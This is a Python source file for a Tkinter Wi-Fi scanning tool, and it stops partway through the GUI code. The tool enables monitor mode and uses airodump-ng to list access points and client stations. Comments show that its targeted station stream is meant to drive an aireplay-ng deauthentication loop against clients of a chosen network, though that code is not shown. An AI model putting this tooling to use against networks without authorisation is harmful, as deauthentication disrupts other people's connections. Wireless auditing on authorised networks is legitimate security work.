#!/usr/bin/env python3
"""WiFi Lab: a complete single-file desktop application."""

from __future__ import annotations

import argparse
from collections.abc import Callable, Iterable
from concurrent.futures import ThreadPoolExecutor
from contextlib import suppress
import csv
from dataclasses import asdict, dataclass, replace
import io
import json
import logging
from logging.handlers import RotatingFileHandler
import math
import os
from pathlib import Path
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import threading
import time
from types import TracebackType
from typing import Any, TypeVar

if __name__ == "__main__" and sys.version_info < (3, 10):
    version = ".".join(str(part) for part in sys.version_info[:3])
    print(
        f"WiFi Lab needs Python 3.10 or newer (found {version}). "
        "See the portable Python setup in README.md, then run ./launch.sh.",
        file=sys.stderr,
    )
    raise SystemExit(2)

try:
    import tkinter as tk
    from tkinter import messagebox, ttk
except ImportError:
    tk = None  # type: ignore[assignment]


PROJECT_ROOT = Path(__file__).resolve().parent
NETWORK_LOG = Path("tmp") / "networks.jsonl"
STATION_LOG = Path("tmp") / "stations.jsonl"
KNOWN_STATIONS = Path("tmp") / "known_stations.json"


# Data models


_BSSID_PATTERN = re.compile(r"^(?:[0-9A-F]{2}:){5}[0-9A-F]{2}$")


def normalize_bssid(value: str) -> str:
    """Return a canonical upper-case BSSID, or an empty string if invalid."""

    normalized = value.strip().replace("-", ":").upper()
    return normalized if _BSSID_PATTERN.fullmatch(normalized) else ""


@dataclass(frozen=True, slots=True)
class AdapterInfo:
    name: str
    mode: str
    enabled: bool
    scan_backend: str = ""
    mac_address: str = ""
    phy: str = ""
    explanation: str = ""

    @property
    def can_scan(self) -> bool:
        return self.enabled and bool(self.scan_backend)

    @property
    def status_title(self) -> str:
        if self.can_scan:
            return "Adapter ready"
        if self.name:
            return "Adapter unavailable"
        return "No monitor-mode adapter detected"


@dataclass(frozen=True, slots=True)
class WiFiNetwork:
    ssid: str
    bssid: str
    channel: int
    signal_strength: int
    security: str
    last_seen: float
    signal_dbm: int | None = None

    def __post_init__(self) -> None:
        object.__setattr__(self, "ssid", self.ssid.strip())
        object.__setattr__(self, "bssid", normalize_bssid(self.bssid))
        object.__setattr__(self, "channel", max(0, int(self.channel)))
        object.__setattr__(
            self, "signal_strength", max(0, min(100, int(self.signal_strength)))
        )
        object.__setattr__(self, "security", self.security.strip() or "Unknown")

    @property
    def display_ssid(self) -> str:
        return self.ssid or "Hidden network"

    @classmethod
    def now(
        cls,
        *,
        ssid: str,
        bssid: str,
        channel: int,
        signal_strength: int,
        security: str,
        signal_dbm: int | None = None,
    ) -> "WiFiNetwork":
        return cls(
            ssid=ssid,
            bssid=bssid,
            channel=channel,
            signal_strength=signal_strength,
            security=security,
            last_seen=time.time(),
            signal_dbm=signal_dbm,
        )


@dataclass(frozen=True, slots=True)
class WiFiStation:
    mac: str
    bssid: str
    channel: int
    signal_strength: int
    last_seen: float
    signal_dbm: int | None = None
    randomized: bool = False

    def __post_init__(self) -> None:
        object.__setattr__(self, "mac", normalize_bssid(self.mac))
        object.__setattr__(self, "bssid", normalize_bssid(self.bssid))
        object.__setattr__(self, "channel", max(0, int(self.channel)))
        object.__setattr__(
            self, "signal_strength", max(0, min(100, int(self.signal_strength)))
        )

    @classmethod
    def now(
        cls,
        *,
        mac: str,
        bssid: str,
        channel: int,
        signal_strength: int,
        signal_dbm: int | None = None,
        randomized: bool = False,
    ) -> "WiFiStation":
        return cls(
            mac=mac,
            bssid=bssid,
            channel=channel,
            signal_strength=signal_strength,
            last_seen=time.time(),
            signal_dbm=signal_dbm,
            randomized=randomized,
        )


def save_network(network: WiFiNetwork, path: Path) -> None:
    """Append one access-point observation to the local JSON Lines file."""

    record = json.dumps(asdict(network), ensure_ascii=False, allow_nan=False)
    path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as output:
        output.write(record + "\n")


def is_locally_administered(mac: str) -> bool:
    """True if the MAC's U/L bit is set (typically MAC randomization)."""

    try:
        first = int(mac.split(":", 1)[0], 16)
    except (ValueError, IndexError):
        return False
    return bool(first & 0x02)


def load_known_stations(path: Path) -> set[str]:
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        return set()
    if not isinstance(data, list):
        return set()
    return {str(item).upper() for item in data if isinstance(item, str)}


def save_known_stations(macs: set[str], path: Path) -> None:
    path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    path.write_text(json.dumps(sorted(macs)), encoding="utf-8")


def save_station(station: WiFiStation, path: Path) -> None:
    """Append one station observation to the local JSON Lines file."""

    record = json.dumps(asdict(station), ensure_ascii=False, allow_nan=False)
    path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as output:
        output.write(record + "\n")


# Configuration


class ConfigurationError(ValueError):
    """Raised when the application configuration cannot be loaded."""


def _integer(
    source: dict[str, Any], name: str, default: int, minimum: int, maximum: int
) -> int:
    value = source.get(name, default)
    if isinstance(value, bool) or not isinstance(value, int):
        raise ConfigurationError(f"'{name}' must be an integer.")
    if not minimum <= value <= maximum:
        raise ConfigurationError(
            f"'{name}' must be between {minimum} and {maximum}."
        )
    return value


def _string(source: dict[str, Any], name: str, default: str = "") -> str:
    value = source.get(name, default)
    if not isinstance(value, str):
        raise ConfigurationError(f"'{name}' must be a string.")
    return value.strip()


@dataclass(frozen=True, slots=True)
class AppConfig:
    application_name: str
    window_width: int
    window_height: int
    preferred_monitor_interface: str
    scan_timeout_seconds: int
    theme: str = "dark"


def load_config(path: str | Path) -> AppConfig:
    config_path = Path(path)
    try:
        raw = json.loads(config_path.read_text(encoding="utf-8"))
    except FileNotFoundError as exc:
        raise ConfigurationError(f"Configuration file not found: {config_path}") from exc
    except json.JSONDecodeError as exc:
        raise ConfigurationError(
            f"Invalid JSON in {config_path.name} at line {exc.lineno}: {exc.msg}"
        ) from exc
    except OSError as exc:
        raise ConfigurationError(f"Could not read {config_path}: {exc}") from exc

    if not isinstance(raw, dict):
        raise ConfigurationError("The configuration root must be a JSON object.")

    return AppConfig(
        application_name=_string(raw, "application_name", "WiFi Lab") or "WiFi Lab",
        window_width=_integer(raw, "window_width", 800, 680, 1920),
        window_height=_integer(raw, "window_height", 720, 600, 1200),
        preferred_monitor_interface=_string(
            raw, "preferred_monitor_interface", "wlan0mon"
        ),
        scan_timeout_seconds=_integer(raw, "scan_timeout_seconds", 15, 3, 120),
        theme=_string(raw, "theme", "dark").lower(),
    )


# Wireless adapter discovery


CommandRunner = Callable[..., subprocess.CompletedProcess]

# Linux wireless link types used by existing monitor interfaces.
_MONITOR_LINK_TYPES = {801, 802, 803}


class AdapterManager:
    """Find an existing monitor interface and confirm airodump-ng is available."""

    def __init__(
        self,
        preferred_interface: str = "wlan0mon",
        *,
        runner: CommandRunner = subprocess.run,
        command_exists: Callable[[str], str | None] = shutil.which,
        sys_class_net: Path = Path("/sys/class/net"),
        logger: logging.Logger | None = None,
    ) -> None:
        self.preferred_interface = preferred_interface
        self._runner = runner
        self._command_exists = command_exists
        self._sys_class_net = sys_class_net
        self._logger = logger or logging.getLogger(__name__)

    def detect(self) -> AdapterInfo:
        interfaces = {row[0]: row for row in self._from_sysfs()}
        interfaces.update((row[0], row) for row in self._from_iw())
        monitors = [row for row in interfaces.values() if row[1] == "monitor"]
        if not monitors:
            return AdapterInfo(
                name="",
                mode="unknown",
                enabled=False,
                explanation="Scan again once a monitor-mode interface is ready.",
            )

        enabled_interfaces = {name: self._is_enabled(name) for name in interfaces}
        active_peer_phys = [
            phy for name, mode, phy, _ in interfaces.values()
            if mode != "monitor" and enabled_interfaces[name]
        ]
        candidates: list[AdapterInfo] = []
        for name, mode, phy, iw_mac in monitors:
            enabled = enabled_interfaces[name]
            shared_radio = any(
                not phy or not peer_phy or peer_phy == phy for peer_phy in active_peer_phys
            )
            backend = "airodump-ng" if enabled and self._command_exists("airodump-ng") else ""
            if not enabled:
                explanation = f"{name} exists but is down. Enable it before scanning."
            elif backend:
                explanation = f"{name} is ready for passive discovery with airodump-ng."
            elif shared_radio:
                explanation = (
                    f"{name} shares its radio with another active interface. "
                    "Install aircrack-ng (airodump-ng) for a current-channel scan."
                )
            else:
                explanation = (
                    f"{name} is in monitor mode. Install aircrack-ng for passive discovery."
                )
            candidates.append(
                AdapterInfo(
                    name=name,
                    mode=mode,
                    enabled=enabled,
                    scan_backend=backend,
                    mac_address=iw_mac or self._read_mac(name),
                    phy=phy,
                    explanation=explanation,
                )
            )

        usable = [item for item in candidates if item.can_scan]
        return min(
            usable or candidates,
            key=lambda item: item.name != self.preferred_interface,
        )

    def _from_iw(self) -> list[tuple[str, str, str, str]]:
        if not self._command_exists("iw"):
            return []
        try:
            result = self._runner(
                ["iw", "dev"],
                capture_output=True,
                text=True,
                timeout=4,
                check=False,
            )
        except (OSError, subprocess.SubprocessError) as exc:
            self._logger.debug("Could not query iw: %s", exc)
            return []
        if result.returncode != 0:
            self._logger.debug("iw dev failed: %s", result.stderr.strip())
            return []
        return parse_iw_interfaces(result.stdout)

    def _from_sysfs(self) -> list[tuple[str, str, str, str]]:
        try:
            paths = sorted(self._sys_class_net.iterdir(), key=lambda path: path.name)
        except OSError as exc:
            self._logger.debug("Could not inspect sysfs adapters: %s", exc)
            return []
        interfaces: list[tuple[str, str, str, str]] = []
        for path in paths:
            try:
                link_type = int((path / "type").read_text().strip())
            except (OSError, ValueError):
                link_type = 0
            monitor = link_type in _MONITOR_LINK_TYPES
            phy_link = path / "phy80211"
            if monitor or (path / "wireless").exists() or phy_link.exists():
                phy = phy_link.resolve().name if phy_link.is_symlink() else ""
                mode = "monitor" if monitor else "unknown"
                interfaces.append((path.name, mode, phy, self._read_mac(path.name)))
        return interfaces

    def _is_enabled(self, name: str) -> bool:
        try:
            flags = (self._sys_class_net / name / "flags").read_text().strip()
            return bool(int(flags, 16) & 1)  # IFF_UP, even without carrier.
        except (OSError, ValueError):
            pass
        if self._command_exists("ip"):
            try:
                result = self._runner(
                    ["ip", "-json", "link", "show", "dev", name],
                    capture_output=True,
                    text=True,
                    timeout=3,
                    check=False,
                )
                if result.returncode == 0:
                    data = json.loads(result.stdout)
                    if data:
                        flags = {str(flag).upper() for flag in data[0].get("flags", [])}
                        return "UP" in flags
            except (OSError, ValueError, subprocess.SubprocessError) as exc:
                self._logger.debug("Could not inspect link state for %s: %s", name, exc)
        try:
            state = (self._sys_class_net / name / "operstate").read_text().strip()
            return state.lower() not in {"down", "notpresent", "lowerlayerdown"}
        except OSError:
            return False

    def _read_mac(self, name: str) -> str:
        try:
            return (self._sys_class_net / name / "address").read_text().strip().upper()
        except OSError:
            return ""


def parse_iw_interfaces(output: str) -> list[tuple[str, str, str, str]]:
    """Parse ``iw dev`` output into name/mode/phy/MAC tuples."""

    interfaces: list[dict[str, str]] = []
    current_phy = ""
    current: dict[str, str] | None = None
    for raw_line in output.splitlines():
        line = raw_line.strip()
        phy_match = re.fullmatch(r"phy#(\d+)", line)
        if phy_match:
            current_phy = f"phy{phy_match.group(1)}"
            continue
        if line.startswith("Interface "):
            if current:
                interfaces.append(current)
            current = {
                "name": line.split(maxsplit=1)[1],
                "mode": "unknown",
                "phy": current_phy,
                "mac": "",
            }
            continue
        if current is None:
            continue
        if line.startswith("type "):
            current["mode"] = line.split(maxsplit=1)[1].lower()
        elif line.startswith("addr "):
            current["mac"] = line.split(maxsplit=1)[1].upper()
    if current:
        interfaces.append(current)
    return [
        (item["name"], item["mode"], item["phy"], item["mac"])
        for item in interfaces
    ]


def ensure_monitor_interface(
    preferred: str, logger: logging.Logger
) -> str | None:
    """Best-effort: make sure a monitor-mode interface exists.

    Returns the monitor interface name if one is (or was made) available,
    otherwise None. Never raises; logs reasons instead.

    Prefers an already-existing monitor VIF; otherwise tries
    `airmon-ng start <base>`, falling back to
    `iw dev <base> set type monitor` + `ip link set <base> up`.

    Must run with CAP_NET_ADMIN (typically: launch with sudo).
    """
    sys_class_net = Path("/sys/class/net")

    def _type_of(name: str) -> int:
        try:
            return int((sys_class_net / name / "type").read_text().strip())
        except (OSError, ValueError):
            return -1

    # 1. Reuse an existing monitor interface if there is one.
    try:
        for path in sorted(sys_class_net.iterdir()):
            if _type_of(path.name) in _MONITOR_LINK_TYPES:
                logger.info("Reusing existing monitor interface %s", path.name)
                return path.name
    except OSError as exc:
        logger.debug("Could not inspect /sys/class/net: %s", exc)

    # 2. Find a managed wireless interface to convert.
    base: str | None = None
    try:
        for path in sorted(sys_class_net.iterdir()):
            if not ((path / "wireless").exists() or (path / "phy80211").exists()):
                continue
            if _type_of(path.name) == 1:  # ARPHRD_ETHER -> managed
                base = path.name
                break
    except OSError as exc:
        logger.debug("Could not enumerate wireless interfaces: %s", exc)
    if base is None:
        logger.warning("No managed wireless interface found to convert")
        return None

    # 3a. airmon-ng path (creates a VIF, usually <base>mon).
    if shutil.which("airmon-ng"):
        try:
            subprocess.run(
                ["airmon-ng", "check", "kill"],
                capture_output=True, text=True, timeout=10, check=False,
            )
            result = subprocess.run(
                ["airmon-ng", "start", base],
                capture_output=True, text=True, timeout=20, check=False,
            )
        except (OSError, subprocess.SubprocessError) as exc:
            logger.warning("airmon-ng failed to launch: %s", exc)
        else:
            if result.returncode == 0:
                try:
                    for path in sys_class_net.iterdir():
                        if _type_of(path.name) in _MONITOR_LINK_TYPES:
                            with suppress(OSError, subprocess.SubprocessError):
                                subprocess.run(
                                    ["ip", "link", "set", path.name, "up"],
                                    capture_output=True, timeout=5, check=False,
                                )
                            logger.info(
                                "airmon-ng started monitor interface %s", path.name
                            )
                            return path.name
                except OSError:
                    pass
            else:
                logger.warning(
                    "airmon-ng start %s failed: %s",
                    base,
                    (result.stderr or result.stdout).strip()[:300],
                )

    # 3b. iw in-place fallback.
    if shutil.which("iw"):
        try:
            subprocess.run(
                ["ip", "link", "set", base, "down"],
                capture_output=True, timeout=5, check=False,
            )
            subprocess.run(
                ["iw", "dev", base, "set", "type", "monitor"],
                capture_output=True, timeout=5, check=True,
            )
            subprocess.run(
                ["ip", "link", "set", base, "up"],
                capture_output=True, timeout=5, check=True,
            )
        except (OSError, subprocess.SubprocessError) as exc:
            logger.warning("iw monitor-mode conversion failed: %s", exc)
            return None
        logger.info("Converted %s to monitor mode in place", base)
        return base

    logger.warning("Neither airmon-ng nor iw is available")
    return None


# Wi-Fi scanning


class ScannerError(RuntimeError):
    """A user-facing Wi-Fi discovery failure."""


@dataclass(frozen=True, slots=True)
class ScanReport:
    networks: list[WiFiNetwork]
    backend: str


class NetworkScanner:
    def __init__(
        self,
        timeout_seconds: int = 15,
        *,
        runner: CommandRunner = subprocess.run,
        logger: logging.Logger | None = None,
    ) -> None:
        self.timeout_seconds = timeout_seconds
        self._runner = runner
        self._logger = logger or logging.getLogger(__name__)

    def scan(self, adapter: AdapterInfo) -> list[WiFiNetwork]:
        if adapter.mode != "monitor":
            raise ScannerError(
                "Passive capture requires an existing monitor-mode interface."
            )
        if not adapter.can_scan:
            raise ScannerError(adapter.explanation or "The Wi-Fi adapter is not ready.")
        self._logger.info(
            "Starting scan on %s using %s", adapter.name, adapter.scan_backend
        )
        networks = self._scan_airodump(adapter.name)
        result = deduplicate_networks(networks)
        self._logger.info("Scan completed with %d unique access points", len(result))
        return result

    def scan_stations(self, adapter: AdapterInfo) -> list[WiFiStation]:
        if adapter.mode != "monitor":
            raise ScannerError(
                "Passive capture requires an existing monitor-mode interface."
            )
        if not adapter.can_scan:
            raise ScannerError(adapter.explanation or "The Wi-Fi adapter is not ready.")
        self._logger.info("Starting station scan on %s", adapter.name)
        stations = self._stations_airodump(adapter.name)
        result = deduplicate_stations(stations)
        self._logger.info(
            "Station scan completed with %d unique stations", len(result)
        )
        return result

    def _scan_airodump(self, interface: str) -> list[WiFiNetwork]:
        with tempfile.TemporaryDirectory(prefix="wifi-lab-") as directory:
            prefix = Path(directory) / "scan"
            command = [
                "airodump-ng",
                "--write", str(prefix),
                "--output-format", "csv",
                "--band", "abg",
                "--write-interval", "1",
                interface,
            ]
            duration_reached = False
            try:
                process = subprocess.Popen(
                    command,
                    stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.PIPE,
                    text=True,
                    start_new_session=True,
                )
                try:
                    _, stderr = process.communicate(timeout=self.timeout_seconds)
                except subprocess.TimeoutExpired:
                    duration_reached = True
                    with suppress(ProcessLookupError):
                        os.killpg(process.pid, signal.SIGINT)
                    try:
                        _, stderr = process.communicate(timeout=3)
                    except subprocess.TimeoutExpired:
                        with suppress(ProcessLookupError):
                            os.killpg(process.pid, signal.SIGKILL)
                        _, stderr = process.communicate(timeout=2)
            except (OSError, subprocess.SubprocessError) as exc:
                raise ScannerError(
                    f"Could not start passive monitor scan: {exc}"
                ) from exc

            csv_files = sorted(Path(directory).glob("scan-*.csv"))
            if not csv_files or (not duration_reached and process.returncode != 0):
                detail = _safe_error(stderr or "")
                if "permission" in detail.lower() or "root" in detail.lower():
                    detail += " Check capture permissions for your desktop user."
                raise ScannerError(f"Channel-hopping monitor scan failed. {detail}")
            try:
                content = csv_files[-1].read_text(
                    encoding="utf-8", errors="replace"
                )
            except OSError as exc:
                raise ScannerError(
                    f"Could not read passive scan results: {exc}"
                ) from exc
            return parse_airodump_csv(content)

    def _stations_airodump(self, interface: str) -> list[WiFiStation]:
        with tempfile.TemporaryDirectory(prefix="wifi-lab-") as directory:
            prefix = Path(directory) / "scan"
            command = [
                "airodump-ng",
                "--write", str(prefix),
                "--output-format", "csv",
                "--band", "abg",
                "--write-interval", "1",
                interface,
            ]
            duration_reached = False
            try:
                process = subprocess.Popen(
                    command,
                    stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.PIPE,
                    text=True,
                    start_new_session=True,
                )
                try:
                    _, stderr = process.communicate(timeout=self.timeout_seconds)
                except subprocess.TimeoutExpired:
                    duration_reached = True
                    with suppress(ProcessLookupError):
                        os.killpg(process.pid, signal.SIGINT)
                    try:
                        _, stderr = process.communicate(timeout=3)
                    except subprocess.TimeoutExpired:
                        with suppress(ProcessLookupError):
                            os.killpg(process.pid, signal.SIGKILL)
                        _, stderr = process.communicate(timeout=2)
            except (OSError, subprocess.SubprocessError) as exc:
                raise ScannerError(
                    f"Could not start passive monitor scan: {exc}"
                ) from exc

            csv_files = sorted(Path(directory).glob("scan-*.csv"))
            if not csv_files or (not duration_reached and process.returncode != 0):
                detail = _safe_error(stderr or "")
                if "permission" in detail.lower() or "root" in detail.lower():
                    detail += " Check capture permissions for your desktop user."
                raise ScannerError(f"Channel-hopping station scan failed. {detail}")
            try:
                content = csv_files[-1].read_text(
                    encoding="utf-8", errors="replace"
                )
            except OSError as exc:
                raise ScannerError(
                    f"Could not read passive station results: {exc}"
                ) from exc
            return parse_airodump_stations(content)

    # ------------------------------------------------------------------
    # Continuous station streaming (used after an AP has been selected).
    # ------------------------------------------------------------------
    def stream_stations(
        self,
        adapter: AdapterInfo,
        target_bssid: str,
        target_channel: int,
        on_station: Callable[[WiFiStation], None],
        stop_event: threading.Event,
    ) -> None:
        """Run a long-lived airodump-ng targeting one BSSID and poll its CSV.

        airodump-ng rewrites its CSV every ``--write-interval`` seconds. We
        read the station section each tick and call ``on_station`` once per
        station per tick, filtered to the target BSSID. This is not
        per-frame (airodump-ng doesn't expose frames), but at 1 Hz it is
        more than enough to drive a deauth loop.

        ``-c <channel>`` disables channel hopping, so capture and injection
        stay on the same channel as the AP.
        """

        if adapter.mode != "monitor":
            raise ScannerError(
                "Continuous monitoring requires a monitor-mode interface."
            )
        target = normalize_bssid(target_bssid)
        if not target:
            raise ScannerError("Continuous monitoring needs a valid target BSSID.")
        if not shutil.which("airodump-ng"):
            raise ScannerError(
                "Continuous station monitoring requires airodump-ng. "
                "Install aircrack-ng."
            )

        with tempfile.TemporaryDirectory(prefix="wifi-lab-stream-") as directory:
            prefix = Path(directory) / "stream"
            command = [
                "airodump-ng",
                "--write", str(prefix),
                "--output-format", "csv",
                "--write-interval", "1",
                "--bssid", target,
            ]
            if target_channel:
                command += ["-c", str(target_channel)]
            command += ["--band", "abg", adapter.name]

            self._logger.info(
                "Starting continuous station stream on %s for %s (ch %s)",
                adapter.name, target, target_channel or "?",
            )
            process: subprocess.Popen[str] | None = None
            try:
                process = subprocess.Popen(
                    command,
                    stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.PIPE,
                    text=True,
                    start_new_session=True,
                )
                # Wait for airodump-ng to create the CSV.
                csv_path: Path | None = None
                deadline = time.time() + 15
                while time.time() < deadline and not stop_event.is_set():
                    if process.poll() is not None:
                        stderr = process.stderr.read() if process.stderr else ""
                        raise ScannerError(
                            f"airodump-ng exited: {_safe_error(stderr)}"
                        )
                    matches = sorted(Path(directory).glob("stream-*.csv"))
                    if matches:
                        csv_path = matches[-1]
                        break
                    time.sleep(0.2)
                if csv_path is None:
                    raise ScannerError("airodump-ng did not create a CSV file.")

                last_emit: dict[str, float] = {}
                # Tick at ~1 Hz. airodump rewrites every second, so we don't
                # need to spin faster than that.
                while not stop_event.is_set():
                    if process.poll() is not None:
                        stderr = process.stderr.read() if process.stderr else ""
                        raise ScannerError(
                            f"airodump-ng exited: {_safe_error(stderr)}"
                        )
                    try:
                        content = csv_path.read_text(
                            encoding="utf-8", errors="replace"
                        )
                    except OSError:
                        time.sleep(0.5)
                        continue

                    stations = parse_airodump_stations(content)
                    now = time.time()
                    for station in stations:
                        if station.bssid != target:
                            continue
                        # Re-emit a given station at most once per second, so
                        # we don't spam on every poll.
                        if now - last_emit.get(station.mac, 0.0) < 0.9:
                            continue
                        last_emit[station.mac] = now
                        try:
                            on_station(station)
                        except Exception:
                            self._logger.exception(
                                "on_station callback failed for %s", station.mac
                            )
                    time.sleep(0.5)
            except OSError as exc:
                raise ScannerError(
                    f"Could not start continuous airodump-ng capture: {exc}"
                ) from exc
            finally:
                if process is not None and process.poll() is None:
                    with suppress(ProcessLookupError):
                        os.killpg(process.pid, signal.SIGINT)
                    try:
                        process.wait(timeout=3)
                    except subprocess.TimeoutExpired:
                        with suppress(ProcessLookupError):
                            os.killpg(process.pid, signal.SIGKILL)
                        with suppress(subprocess.TimeoutExpired):
                            process.wait(timeout=2)
                self._logger.info(
                    "Continuous station stream stopped for %s", target
                )


def _safe_error(stderr: str) -> str:
    lines = [line.strip() for line in stderr.splitlines() if line.strip()]
    if not lines:
        return "Check that the interface is enabled and available."
    return lines[-1][:300]


def parse_airodump_csv(output: str) -> list[WiFiNetwork]:
    networks: list[WiFiNetwork] = []
    reader = csv.reader(io.StringIO(output))
    in_access_points = False
    for row in reader:
        stripped = [value.strip() for value in row]
        if stripped and stripped[0] == "BSSID":
            in_access_points = True
            continue
        if stripped and stripped[0] == "Station MAC":
            break
        if not in_access_points or len(stripped) < 14:
            continue
        bssid = normalize_bssid(stripped[0])
        if not bssid:
            continue
        signal_dbm = _valid_dbm(_to_int(stripped[8], -100))
        privacy = stripped[5].upper()
        if privacy in {"", "OPN"}:
            security = "Open"
        elif "WPA3" in privacy:
            security = "WPA2/WPA3" if "WPA2" in privacy else "WPA3"
        elif "WPA2" in privacy:
            security = "WPA2"
        elif "WPA" in privacy:
            security = "WPA"
        elif "WEP" in privacy:
            security = "WEP"
        else:
            security = privacy
        networks.append(
            WiFiNetwork.now(
                ssid=stripped[13],
                bssid=bssid,
                channel=_to_int(stripped[3]),
                signal_strength=dbm_to_percent(signal_dbm),
                security=security,
                signal_dbm=signal_dbm,
            )
        )
    return networks


def parse_airodump_stations(output: str) -> list[WiFiStation]:
    stations: list[WiFiStation] = []
    reader = csv.reader(io.StringIO(output))
    in_stations = False
    for row in reader:
        stripped = [value.strip() for value in row]
        if stripped and stripped[0] == "Station MAC":
            in_stations = True
            continue
        if not in_stations or len(stripped) < 6:
            continue
        mac = normalize_bssid(stripped[0])
        if not mac:
            continue
        signal_dbm = _valid_dbm(_to_int(stripped[3], -100))
        stations.append(
            WiFiStation.now(
                mac=mac,
                bssid=normalize_bssid(stripped[5]),
                channel=0,  # airodump's station CSV has no channel column
                signal_strength=dbm_to_percent(signal_dbm),
                signal_dbm=signal_dbm,
                randomized=is_locally_administered(mac),
            )
        )
    return stations


def deduplicate_networks(networks: Iterable[WiFiNetwork]) -> list[WiFiNetwork]:
    by_bssid: dict[str, WiFiNetwork] = {}
    for network in networks:
        if not network.bssid:
            continue
        existing = by_bssid.get(network.bssid)
        if existing is None or (
            network.signal_strength,
            network.last_seen,
        ) > (existing.signal_strength, existing.last_seen):
            by_bssid[network.bssid] = network
    return sorted(
        by_bssid.values(),
        key=lambda item: (-item.signal_strength, item.display_ssid.casefold(), item.bssid),
    )


def deduplicate_stations(stations: Iterable[WiFiStation]) -> list[WiFiStation]:
    by_mac: dict[str, WiFiStation] = {}
    for station in stations:
        if not station.mac:
            continue
        existing = by_mac.get(station.mac)
        if existing is None or (
            station.signal_strength,
            station.last_seen,
        ) > (existing.signal_strength, existing.last_seen):
            by_mac[station.mac] = station
    return sorted(
        by_mac.values(),
        key=lambda item: (-item.signal_strength, item.mac),
    )


def dbm_to_percent(dbm: int) -> int:
    return max(0, min(100, 2 * (int(dbm) + 100)))


def _valid_dbm(dbm: int) -> int:
    # Airodump uses -1 when the driver did not provide a real signal reading.
    return dbm if -100 <= dbm <= -10 else -100


def _to_int(value: object, default: int = 0) -> int:
    try:
        return int(float(str(value).strip()))
    except (TypeError, ValueError):
        return default


# Tkinter interface


T = TypeVar("T")


class MainWindow:
    def __init__(
        self, root: tk.Tk, config: AppConfig, *, assets: Path, logger: logging.Logger
    ) -> None:
        self.root = root
        self.config = config
        self._logger = logger
        self._adapter_manager = AdapterManager(
            config.preferred_monitor_interface,
            logger=logger,
        )
        self._scanner = NetworkScanner(config.scan_timeout_seconds, logger=logger)
        self._executor = ThreadPoolExecutor(max_workers=2, thread_name_prefix="wifi-lab")
        self._networks: dict[str, WiFiNetwork] = {}
        self._stations: dict[str, WiFiStation] = {}
        self._known_stations: set[str] = load_known_stations(
            PROJECT_ROOT / KNOWN_STATIONS
        )
        self._selected: WiFiNetwork | None = None
        self._busy = False
        self._closing = False

        # Continuous target-AP monitoring state.
        self._monitoring = False
        self._monitor_stop: threading.Event | None = None
        self._monitor_future = None
        self._monitor_target: str = ""
        self._monitor_adapter: AdapterInfo | None = None
        self._monitor_seen_count = 0
        # Per-station gate for the background aireplay-ng hook. Keyed by
        # station MAC so one station's deauth doesn't starve another's.
        self._hook_procs: dict[str, subprocess.Popen[bytes]] = {}

        root.title(config.application_name)
        width = min(config.window_width, max(1, root.winfo_screenwidth() - 24))
        height = min(config.window_height, max(1, root.winfo_screenheight() - 72))
        root.geometry(f"{width}x{height}")
        root.minsize(min(width, 280), min(height, 180))
        self._padding = 8 if height < 540 else 16
        root.protocol("WM_DELETE_WINDOW", self._close)
        try:
            self._icon = tk.PhotoImage(file=str(assets / "icon.png"))
            root.iconphoto(True, self._icon)
        except tk.TclError:
            logger.debug("Could not load window icon", exc_info=True)

        self._configure_style()
        self._build()
        self._detect()

    def _configure_style(self) -> None:
        style = ttk.Style(self.root)
        if self.config.theme != "dark":
            return
        style.theme_use("clam")
        background = "#111827"
        panel = "#202938"
        text = "#e5e7eb"
        style.configure("TFrame", background=background)
        style.configure("TLabel", background=background, foreground=text)
        style.configure("TButton", background=panel, foreground=text, padding=(10, 6))
        style.map(
            "TButton",
            background=[("active", "#374151")],
            foreground=[("disabled", "#9ca3af")],
        )
        style.configure(
            "Treeview", background=panel, fieldbackground=panel, foreground=text
        )
        style.configure("Treeview.Heading", background="#374151", foreground=text)
        style.map("Treeview", background=[("selected", "#1d4ed8")])

    def _build(self) -> None:
        outer = ttk.Frame(self.root)
        outer.pack(fill="both", expand=True)
        color = (
            ttk.Style(self.root).lookup("TFrame", "background")
            or self.root.cget("background")
        )
        self._viewport = tk.Canvas(outer, background=color, highlightthickness=0)
        page_scroll = ttk.Scrollbar(outer, orient="vertical", command=self._viewport.yview)
        page_scroll.pack(side="right", fill="y")
        self._viewport.configure(yscrollcommand=page_scroll.set)
        self._viewport.pack(side="left", fill="both", expand=True)
        frame = ttk.Frame(self._viewport, padding=self._padding)
        self._page = self._viewport.create_window((0, 0), window=frame, anchor="nw")
        frame.bind("<Configure>", self._update_scroll_region)
        ttk.Label(
            frame, text=self.config.application_name,
            font=("TkDefaultFont", 16 if self._padding == 8 else 20, "bold"),
        ).pack(anchor="w")

        self._adapter_label = ttk.Label(frame, text="Checking monitor-mode adapters…")
        self._adapter_label.pack(fill="x", pady=(4, 0))
        self._scan_button = ttk.Button(frame, text="Scan Wi-Fi", command=self._scan)
        self._scan_button.pack(anchor="w", pady=(4, 6))

        table = ttk.Frame(frame)
        table.pack(fill="both", expand=True)
        columns = ("network", "channel", "signal", "security")
        self._table = ttk.Treeview(
            table, columns=columns, show="headings", selectmode="browse", height=3
        )
        for name, title, width in (
            ("network", "Network", 210),
            ("channel", "Ch.", 60),
            ("signal", "Signal", 70),
            ("security", "Security", 100),
        ):
            self._table.heading(name, text=title)
            is_name = name == "network"
            self._table.column(
                name, width=width, minwidth=1, stretch=is_name,
                anchor="w" if is_name else "center",
            )
        self._table_scroll = ttk.Scrollbar(
            table, orient="vertical", command=self._table.yview
        )
        self._table.configure(yscrollcommand=self._table_scroll.set)
        self._table_scroll.pack(side="right", fill="y")
        self._table.pack(side="left", fill="both", expand=True)
        self._table.bind("<<TreeviewSelect>>", self._select_network)

        self._selected_label = ttk.Label(
            frame, text="Select a network to see its details.", wraplength=445
        )
        self._selected_label.pack(fill="x", pady=(6, 3))
        self._save_button = ttk.Button(frame, text="Save", command=self._save)
        self._save_button.pack(anchor="e", pady=(3, 6))

        ttk.Label(
            frame,
            text="Stations (client devices)",
